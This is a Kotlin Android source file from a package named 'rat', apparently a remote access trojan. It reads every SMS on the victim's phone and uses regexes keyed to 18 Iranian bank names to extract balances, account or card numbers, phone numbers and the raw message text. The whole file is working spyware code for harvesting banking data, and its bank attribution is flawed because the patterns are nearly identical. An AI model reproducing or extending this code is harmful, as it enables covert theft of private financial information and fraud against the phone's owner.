package com.nil.rat

import android.content.Context
import android.provider.Telephony
import java.util.regex.Pattern

class SmsParser(private val context: Context) {

    data class BankSms(
        val bankName: String,
        val accountNumber: String,
        val balance: String,
        val phoneNumber: String,
        val rawSms: String
    )

    private val bankPatterns = listOf(
        "ملی" to Pattern.compile("(?:موجودی|موجودی حساب|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "ملت" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "صادرات" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "تجارت" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "پارس‌یان" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "پاسارگاد" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "سینا" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "سپه" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "کشاورزی" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "رفاه" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "مهر ایران" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "قوامین" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "شهر" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "دی" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "اقتصاد نوین" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "توسعه تعاون" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "گردشگری" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?"),
        "ایران زمین" to Pattern.compile("(?:موجودی|مانده):?\\s*([0-9,]+)\\s*(?:ریال)?")
    )

    private val accountPattern = Pattern.compile("(?:حساب|کارت|شبا):?\\s*([0-9\\-]+)")
    private val phonePattern = Pattern.compile("(09[0-9]{9})")

    fun getBankBalances(): List<BankSms> {
        val results = mutableListOf<BankSms>()
        val cursor = context.contentResolver.query(
            Telephony.Sms.CONTENT_URI, null, null, null, null
        )
        cursor?.use {
            while (it.moveToNext()) {
                val body = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.BODY)) ?: continue
                val address = it.getString(it.getColumnIndexOrThrow(Telephony.Sms.ADDRESS)) ?: ""
                
                for ((bank, pattern) in bankPatterns) {
                    val matcher = pattern.matcher(body)
                    if (matcher.find()) {
                        val balance = matcher.group(1) ?: "0"
                        val accMatcher = accountPattern.matcher(body)
                        val account = if (accMatcher.find()) accMatcher.group(1) ?: "N/A" else "N/A"
                        val phoneMatcher = phonePattern.matcher(body)
                        val phone = if (phoneMatcher.find()) phoneMatcher.group(1) ?: "N/A" else "N/A"
                        
                        results.add(BankSms(bank, account, balance, phone, body))
                        break
                    }
                }
            }
        }
        return results
    }
}